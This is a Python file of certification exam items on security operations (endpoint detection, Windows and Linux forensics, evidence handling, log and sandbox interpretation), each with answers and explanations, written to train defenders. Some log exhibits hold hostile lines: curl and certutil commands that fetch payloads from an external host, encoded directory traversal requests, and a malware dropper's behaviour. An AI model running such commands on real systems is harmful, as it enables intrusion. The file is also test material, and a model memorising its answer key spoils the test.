from core import Q

Q(3, "3.1", "M", "Multiple choice",
  "Which advantage does a host-based IDS have over a network-based IDS?",
  ("It can observe activity on the host after decryption and confirm the attack's effect on that system", "HIDS sees file, registry, process, and log changes regardless of network encryption."),
  [("It monitors traffic for every host on the segment", "That is a NIDS advantage."),
   ("It cannot be disabled by an attacker with administrative rights", "A privileged attacker can tamper with host agents; tamper protection helps but is not absolute."),
   ("It requires no software on the endpoint", "HIDS is host software by definition.")],
  "HIDS = deep on one host; NIDS = broad on the wire.",
  "HIDS vs. NIDS")

Q(3, "3.1", "M", "Multiple choice",
  "An endpoint product scores a never-before-seen executable as 96% likely malicious based on structural features and blocks it before execution. Which detection method is this?",
  ("Predictive AI / machine-learning classification", "A trained model predicts maliciousness without a signature, before the file runs."),
  [("Hash-based signature matching", "There is no prior hash for a never-seen file."),
   ("Retrospective detection", "Retrospective detection re-evaluates files after new intelligence arrives, after the fact."),
   ("Sandbox detonation", "A sandbox executes the file to observe behavior; this decision was pre-execution and static.")],
  "Blueprint 3.1 (v1.2) explicitly adds 'predictive AI' alongside rules and signatures.",
  "Endpoint detection methods")

Q(3, "3.1", "E", "Multiple choice",
  "Which endpoint control limits lateral movement from an infected peer on the same subnet, traffic that never crosses the perimeter firewall?",
  ("Host-based firewall", "Host firewalls filter inbound connections at each host, including from same-subnet peers."),
  [("Web proxy", "Proxies handle outbound web traffic."),
   ("Email gateway", "Unrelated to host-to-host traffic."),
   ("NetFlow collector", "NetFlow observes; it does not block.")],
  "East-west traffic within a subnet bypasses network chokepoints.",
  "Host-based firewalls")

Q(3, "3.1", "M", "Multiple choice",
  "Which application control approach provides the strongest protection against unknown malware on a fixed-function kiosk?",
  ("Application allowlisting using publisher rules", "Only approved, signed software can run; unknown executables are denied by default."),
  [("Blocklisting known malicious hashes", "Blocklists cannot stop unknown threats."),
   ("Weekly antivirus full scans", "Scans are periodic and signature-dependent."),
   ("Path rules allowing any program in the user's Downloads folder", "This would allow attacker-dropped files to run.")],
  "Allowlisting is default-deny; publisher rules survive updates, unlike hash rules.",
  "Application allowlisting")

Q(3, "3.2", "M", "Multiple choice",
  "Which observation about Windows processes is MOST suspicious?",
  ("svchost.exe running from C:\\Users\\Public\\ with explorer.exe as its parent", "Legitimate svchost.exe runs from System32 with services.exe as parent."),
  [("lsass.exe running from C:\\Windows\\System32 with parent wininit.exe", "This is normal."),
   ("services.exe with parent wininit.exe", "This is normal."),
   ("explorer.exe in C:\\Windows started by userinit.exe", "This is normal; userinit exits afterward.")],
  "Know normal parent-child relationships and paths; masquerading malware gets one or both wrong.",
  "Windows process analysis")

Q(3, "3.2", "E", "Multiple choice",
  "Which Windows registry location is a common persistence mechanism that runs a program each time the current user logs on?",
  ("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Values here launch at the user's logon."),
  [("HKLM\\HARDWARE\\DESCRIPTION\\System", "Describes hardware; not an autostart location."),
   ("HKCR\\.txt", "File association for .txt files."),
   ("HKCU\\Control Panel\\Colors", "Display color settings.")],
  "Also check RunOnce, services, scheduled tasks, Winlogon, and startup folders.",
  "Windows registry persistence")

Q(3, "3.2", "M", "Log interpretation",
  "What does the exhibit indicate?",
  ("A successful RDP logon by the built-in administrator from an external IP", "Event 4624 with logon type 10 is RemoteInteractive (RDP); the source is a public address."),
  [("A failed network logon over SMB", "Failure is 4625; type 3 would be network."),
   ("A scheduled task running as administrator", "That would be logon type 4 (batch)."),
   ("The Security log being cleared", "That is Event 1102.")],
  "4624 = success, 4625 = failure; type 2 console, 3 network, 10 RDP.",
  "Windows event log interpretation",
  code="EventID: 4624   An account was successfully logged on.\nLogon Type: 10\nAccount Name: Administrator   Account Domain: WEB01\nSource Network Address: 185.220.101.33   Source Port: 0\nLogon Process: User32   Authentication Package: Negotiate\nTimeCreated: 2026-06-03T03:12:44Z")

Q(3, "3.2", "M", "Multiple choice",
  "An analyst finds Windows Security Event ID 1102 on a domain controller at 02:31. What should this prompt?",
  ("Treat it as possible anti-forensics: the Security audit log was cleared, so identify who did it and recover logs from the SIEM", "1102 records that the Security log was cleared, which attackers do to hide activity."),
  [("Ignore it; 1102 is a routine service start", "Service installation is 7045 (System); 1102 is a log clear."),
   ("It indicates a successful logon", "That is 4624."),
   ("It indicates a new user account", "That is 4720.")],
  "Forwarding logs to a SIEM in near real time defeats local log clearing.",
  "Windows event IDs")

Q(3, "3.2", "M", "Multiple choice",
  "On a Linux server, which file stores password hashes and is readable only by root?",
  ("/etc/shadow", "Hashes live in /etc/shadow, protected from ordinary users."),
  [("/etc/passwd", "World-readable account list; hashes moved out to shadow."),
   ("/etc/group", "Group memberships."),
   ("/var/log/auth.log", "Authentication log, not credentials.")],
  "Also check /etc/passwd for unexpected UID 0 accounts.",
  "Linux file system")

Q(3, "3.2", "M", "Multiple choice",
  "A Linux binary shows permissions -rwsr-xr-x and is owned by root. What is the security significance?",
  ("The SUID bit makes it run with root's privileges regardless of who executes it", "SUID binaries are privilege-escalation targets; unexpected ones may be backdoors."),
  [("The sticky bit prevents users from deleting it", "The sticky bit (t) applies to directories like /tmp."),
   ("It is a symbolic link to a root shell", "Links show 'l' as the first character."),
   ("It can only be executed by root", "The execute bits for group and others are set.")],
  "Hunt with find / -perm -4000 and compare to a known-good baseline.",
  "Linux permissions")

Q(3, "3.2", "E", "Multiple choice",
  "Which Linux command lists listening TCP and UDP sockets along with the owning process?",
  ("ss -tulpn", "-t TCP, -u UDP, -l listening, -p process, -n numeric."),
  [("ps -ef", "Lists processes, not sockets."),
   ("chmod 755", "Changes permissions."),
   ("last -f /var/log/wtmp", "Shows login history.")],
  "netstat -tulpn is the legacy equivalent.",
  "Linux command-line tools")

Q(3, "3.2", "M", "Multiple choice",
  "Which NTFS feature can hide an executable inside another file, such that it does not appear in a normal directory listing?",
  ("Alternate Data Streams", "Data can be stored in a named stream such as report.txt:payload.exe."),
  [("The Master File Table", "The MFT indexes files; it is not a hiding mechanism by itself."),
   ("Volume Shadow Copy", "Point-in-time snapshots of a volume."),
   ("FAT32 long file names", "A FAT feature; FAT does not support ADS.")],
  "dir /r and Get-Item -Stream * reveal streams; Zone.Identifier ADS marks internet downloads.",
  "NTFS artifacts")

Q(3, "3.3", "M", "Multiple choice",
  "Which is an indicator of attack (IOA) rather than an indicator of compromise (IOC)?",
  ("An unsigned process opening a handle to lsass.exe memory with read access", "This behavior reveals intent (credential dumping) as it happens, regardless of tool."),
  [("The SHA-256 hash of a known Mimikatz build", "A static artifact: IOC."),
   ("A known C2 domain from threat intelligence", "An IOC."),
   ("A registry key name used by a specific malware family", "An IOC.")],
  "IOCs are artifacts left behind; IOAs are behaviors in progress.",
  "IOC vs. IOA")

Q(3, "3.3", "E", "Multiple choice",
  "What is the purpose of chain of custody documentation?",
  ("To record every person who collected, handled, or transferred evidence, and when, preserving its integrity and admissibility", "Gaps in custody undermine evidence even when it is genuine."),
  [("To list all indicators of compromise found", "That is an IOC report."),
   ("To determine the threat actor's identity", "That is attribution."),
   ("To encrypt evidence for storage", "Encryption may protect evidence, but custody is documentation.")],
  "Record ID, description, hashes, collector, times, transfers, and storage.",
  "Chain of custody")

Q(3, "3.3", "H", "Scenario",
  "An analyst attributes an intrusion to a named APT group solely because the malware contains Cyrillic strings and compile times matching Moscow business hours. What is the main concern?",
  ("Such artifacts are easily planted as false flags; actor attribution requires multiple independent lines of evidence", "Language strings and timestamps are trivially manipulated."),
  [("Attribution is never useful to defenders", "Actor attribution informs threat modeling and anticipating TTPs."),
   ("Compile times are encrypted and unreadable", "PE timestamps are readable (and forgeable)."),
   ("Only law enforcement may record attribution data", "SOCs routinely record technical and actor attribution.")],
  "Prioritize technical attribution (assets, accounts, processes) during response; treat actor attribution cautiously.",
  "Attribution")

Q(3, "3.3", "M", "Multiple choice",
  "Which BEST describes the role of assets in attribution during an investigation?",
  ("Identifying which systems, accounts, and data were involved determines scope, impact, and the owners to engage", "Asset context answers what was affected and how much it matters."),
  [("Assets identify the threat actor's nationality", "Assets describe the victim side."),
   ("Assets are only relevant for insurance claims", "They are central to scope and response."),
   ("Assets replace the need for chain of custody", "Unrelated.")],
  "Attribution in 3.3 includes assets, actor, IOCs, IOAs, and chain of custody.",
  "Attribution: assets")

Q(3, "3.4", "M", "Multiple choice",
  "A hash-verified bit-for-bit image of a suspect drive is presented in court in place of the original drive. How is it best classified?",
  ("Best evidence", "Courts generally accept a verified forensic duplicate as best evidence when its integrity is proven by matching hashes."),
  [("Indirect evidence", "Indirect evidence requires inference; the image is a faithful copy of the original."),
   ("Corroborative evidence", "Corroborative evidence supports other evidence from a separate source."),
   ("Hearsay", "Not applicable to a verified forensic copy.")],
  "Best evidence = original or the most reliable verified copy.",
  "Evidence types")

Q(3, "3.4", "M", "Multiple choice",
  "VPN logs show user jdoe connected at 22:05, and badge records show jdoe left the building at 17:30. File-server logs show jdoe's account deleted files at 22:20. How are the VPN and badge records best described relative to the file-server log?",
  ("Corroborative evidence", "They come from independent sources and support the conclusion that the activity was remote."),
  [("Best evidence", "They are not the original record of the deletion itself."),
   ("Direct evidence that jdoe personally deleted the files", "Account activity does not prove who was at the keyboard."),
   ("Inadmissible evidence", "Nothing suggests they are inadmissible.")],
  "Account activity is indirect evidence of a person's action; independent sources corroborate it.",
  "Corroborative vs. indirect evidence")

Q(3, "3.4", "E", "Multiple choice",
  "Logs show a user's account was active when a confidential file was copied, but nothing shows who was physically at the keyboard. What type of evidence is the account activity regarding the person?",
  ("Indirect (circumstantial) evidence", "Linking the account to the person requires an inference."),
  [("Best evidence", "Best evidence concerns originality of the evidence item."),
   ("Direct evidence", "Direct evidence proves the fact without inference, e.g., video of the act."),
   ("Corroborative evidence", "Corroborative evidence supports other evidence; here it is the primary inference.")],
  "Indirect does not mean weak; it means inference is needed.",
  "Indirect evidence")

Q(3, "3.5", "M", "Log interpretation",
  "What event does the exhibit show, and what is the highest-priority follow-up?",
  ("A successful SSH brute force against the deploy account followed by sudo use; contain the host and investigate the downloaded script", "Many failures (including invalid users) then an accepted password from the same IP, then privileged command execution."),
  [("A failed brute force with no success; no further action needed", "The 'Accepted password' line shows success."),
   ("An authorized administrator performing maintenance", "Login from an IP that just attempted many invalid users is not normal maintenance."),
   ("A SYN flood against SSH", "These are authentication events, not TCP state exhaustion.")],
  "Read logs for who, what, when, where, how, and outcome; the outcome here is success.",
  "Linux log interpretation",
  code="Jun  3 02:11:41 web01 sshd[2231]: Failed password for invalid user oracle from 45.142.120.9 port 51022 ssh2\nJun  3 02:11:43 web01 sshd[2231]: Failed password for root from 45.142.120.9 port 51040 ssh2\n... 1,422 more failures from 45.142.120.9 ...\nJun  3 02:14:07 web01 sshd[2290]: Accepted password for deploy from 45.142.120.9 port 52211 ssh2\nJun  3 02:15:30 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.5/k.sh")

Q(3, "3.5", "M", "Log interpretation",
  "Which event does the SIEM alert in the exhibit describe?",
  ("Password spraying with three successful compromises", "Few attempts per account across 104 accounts from one IP, with three successes."),
  [("A brute-force attack against a single account", "Brute force targets one account with many passwords; here many accounts are targeted."),
   ("A denial-of-service attack against Exchange Online", "The events are authentication attempts, not service disruption."),
   ("Benign failed logins from users with expired passwords", "A single hosting-provider IP targeting 104 users is not benign.")],
  "Prioritize the successes: revoke sessions, reset credentials, check MFA and mailbox rules.",
  "SIEM log interpretation",
  code="Rule: Possible Password Spray (Azure AD)   Severity: High   Count: 312\nusers: 104 distinct   src_ip: 198.51.100.77 (hosting ASN)\nresult: 50126 invalid credentials x309, Success x3 (aking, rtorres, jlu)\nwindow: 2026-06-03 04:00-04:22 UTC")

Q(3, "3.5", "H", "Log interpretation",
  "In the SOAR case log in the exhibit, what is the analyst's next required action?",
  ("Review and approve or reject the pending conditional-access block of the source IP", "The playbook paused at a decision point requiring human approval."),
  [("Manually revoke tokens for the three users", "The log shows token revocation already succeeded."),
   ("Re-run enrichment because it failed", "Enrichment completed with results."),
   ("Close the case as a false positive", "Successful compromises and automated containment indicate a true positive.")],
  "Read SOAR logs as a sequence of automated actions and decision points.",
  "SOAR log interpretation",
  code="[04:23:10] Playbook 'Account Compromise v3' triggered by SIEM case #8841\n[04:23:12] Enrichment: 198.51.100.77 -> reputation score 100, ASN hosting\n[04:23:15] Action: Revoke refresh tokens (aking, rtorres, jlu) -> SUCCESS\n[04:23:16] Action: Force password reset -> SUCCESS\n[04:23:18] Decision: analyst approval required to block IP in conditional access -> PENDING")

Q(3, "3.5", "M", "Log interpretation",
  "What does the process creation event in the exhibit indicate?",
  ("A living-off-the-land download: Excel launched certutil to fetch an executable into a temp folder", "certutil -urlcache -f retrieves remote files; Office spawning it indicates a malicious document."),
  [("A routine certificate renewal by IT", "Certificate renewal does not download .exe files to a user's Temp folder via Excel."),
   ("A Windows Update process", "Updates do not use certutil from Excel."),
   ("A failed logon", "This is a process creation event, not authentication.")],
  "Office applications spawning LOLBins (certutil, mshta, rundll32, powershell) is a high-fidelity indicator.",
  "Command-line log interpretation",
  code="Sysmon EventID 1 (Process Create)\nParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\nImage: C:\\Windows\\System32\\certutil.exe\nCommandLine: certutil.exe -urlcache -split -f http://203.0.113.5/u.txt C:\\Users\\mlee\\AppData\\Local\\Temp\\u.exe\nUser: CORP\\mlee")

Q(3, "3.5", "M", "Log interpretation",
  "What do the web server log entries in the exhibit show?",
  ("A directory traversal attempt that may have succeeded on the second request", "Encoded ../ sequences targeting /etc/passwd; the second returned 200 with a plausible file size."),
  [("SQL injection that dumped the database", "No SQL syntax is present."),
   ("Reflected XSS", "No script content."),
   ("A legitimate health check", "Health checks do not request /etc/passwd.")],
  "%2e is '.', so .%2e is '..'. Status code and size indicate outcome.",
  "Application log interpretation",
  code="203.0.113.66 - - [03/Jun/2026:09:41:03 +0000] \"GET /../../../../etc/passwd HTTP/1.1\" 400 226 \"-\" \"Nmap Scripting Engine\"\n203.0.113.66 - - [03/Jun/2026:09:41:04 +0000] \"GET /cgi-bin/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1\" 200 1876 \"-\" \"curl/8.4.0\"")

Q(3, "3.6", "M", "Log interpretation",
  "Based on the sandbox report in the exhibit, which artifact should be used to search other endpoints for the dropped file?",
  ("The SHA-256 hash of svch0st.exe", "A file hash identifies the exact dropped file across endpoints and threat intel."),
  [("The file name svch0st.exe", "Names are trivially changed and may collide with legitimate files."),
   ("The sample's threat score of 95", "A score is a verdict, not a searchable artifact."),
   ("The Word document's file size", "Size is not a reliable identifier.")],
  "Hashes are precise but brittle: one changed byte produces a new hash, so also hunt behaviors.",
  "Interpreting sandbox output: hashes",
  code="Sample: invoice_0612.docm   SHA-256: 5f2b8c...e91a   Threat score: 95/100\n[95] Office document spawned PowerShell with encoded command\n[90] Wrote PE to %TEMP%\\svch0st.exe and executed it\n[85] Persistence: HKCU\\...\\Run\\Updater = %TEMP%\\svch0st.exe\n[80] HTTP POST to http://cdn-update-check.example.top/gate.php every 60 s\nDropped: svch0st.exe  SHA-256: a77d...0c3")

Q(3, "3.6", "M", "Multiple choice",
  "Based on the sandbox report in the exhibit, which behavior confirms the malware established persistence?",
  ("Creation of the HKCU Run value 'Updater' pointing to svch0st.exe", "Run keys execute at each logon, surviving reboots."),
  [("HTTP POST to gate.php every 60 seconds", "That is C2 beaconing, not persistence."),
   ("Word spawning PowerShell", "That is execution (exploitation stage)."),
   ("The threat score of 95", "A score is not a behavior.")],
  "Map each sandbox behavior to a kill-chain phase: execution, installation (persistence), C2.",
  "Interpreting sandbox output: behaviors",
  code="Sample: invoice_0612.docm   Threat score: 95/100\n[95] Office document spawned PowerShell with encoded command\n[90] Wrote PE to %TEMP%\\svch0st.exe and executed it\n[85] Registry: HKCU\\...\\Run\\Updater = %TEMP%\\svch0st.exe\n[80] HTTP POST to http://cdn-update-check.example.top/gate.php every 60 s")

Q(3, "3.6", "H", "Multiple choice",
  "A sample receives a clean verdict in a sandbox, but EDR later observes it beaconing on a user's laptop. What is the most likely explanation?",
  ("The malware detected the sandbox environment or delayed execution beyond the analysis window", "Evasive malware checks for VM artifacts, user activity, or sleeps before acting."),
  [("Sandboxes cannot analyze executables", "Executables are the primary sandbox input."),
   ("The hash changed while in the sandbox", "Hashes do not change during analysis."),
   ("EDR cannot see network connections", "EDR records per-process network activity.")],
  "A clean sandbox result is not proof of safety.",
  "Sandbox limitations")

Q(3, "3.7", "M", "Multiple choice",
  "Why are SHA-256 hashes preferred over MD5 as IOCs for file identification?",
  ("MD5 is vulnerable to practical collisions, so two different files could share an MD5", "SHA-256 has no known practical collisions."),
  [("SHA-256 hashes are shorter and easier to type", "SHA-256 (64 hex characters) is longer than MD5 (32)."),
   ("MD5 cannot be computed on Windows", "MD5 is widely available."),
   ("SHA-256 encrypts the file", "Hashing is one-way; it does not encrypt.")],
  "MD5 and SHA-1 may still appear in feeds for compatibility, but SHA-256 is the standard identifier.",
  "Hashes")

Q(3, "3.7", "E", "Multiple choice",
  "In a sandbox report, the URL http://cdn-update-check.example.top/gate.php appears in repeated POST requests. What is the most appropriate use of this indicator?",
  ("Block the domain at DNS and proxy, and search proxy and DNS logs for prior contact from other hosts", "URLs and domains are both blocking and hunting pivots."),
  [("Add the URL to the email allowlist", "Allowlisting a C2 domain would help the attacker."),
   ("Ignore it because the domain contains 'cdn'", "Look-alike naming is designed to blend in."),
   ("Submit it as a hash to antivirus", "A URL is not a file hash.")],
  "Turn each indicator into a block and a search.",
  "URLs as indicators")

Q(3, "3.2", "H", "Log interpretation",
  "What does the sequence in the exhibit most likely indicate?",
  ("Lateral movement: one workstation authenticating over the network to many servers in minutes", "Repeated type 3 logons from one source to many hosts with the same account is a lateral-movement pattern."),
  [("A user unlocking their own workstation repeatedly", "Unlock is logon type 7 on the local host."),
   ("Normal RDP sessions from a jump server", "RDP is type 10, not 3."),
   ("Scheduled tasks on each server", "Batch logons are type 4.")],
  "Logon type, source, and breadth over time reveal movement.",
  "Windows logon types",
  code="Time      Host     EventID  LogonType  Account       SourceIP\n13:02:10  FS01     4624     3          CORP\\helpdesk  10.20.5.71\n13:02:41  SQL02    4624     3          CORP\\helpdesk  10.20.5.71\n13:03:05  APP03    4624     3          CORP\\helpdesk  10.20.5.71\n13:03:30  DC01     4624     3          CORP\\helpdesk  10.20.5.71\n13:03:55  HR-FS    4624     3          CORP\\helpdesk  10.20.5.71")
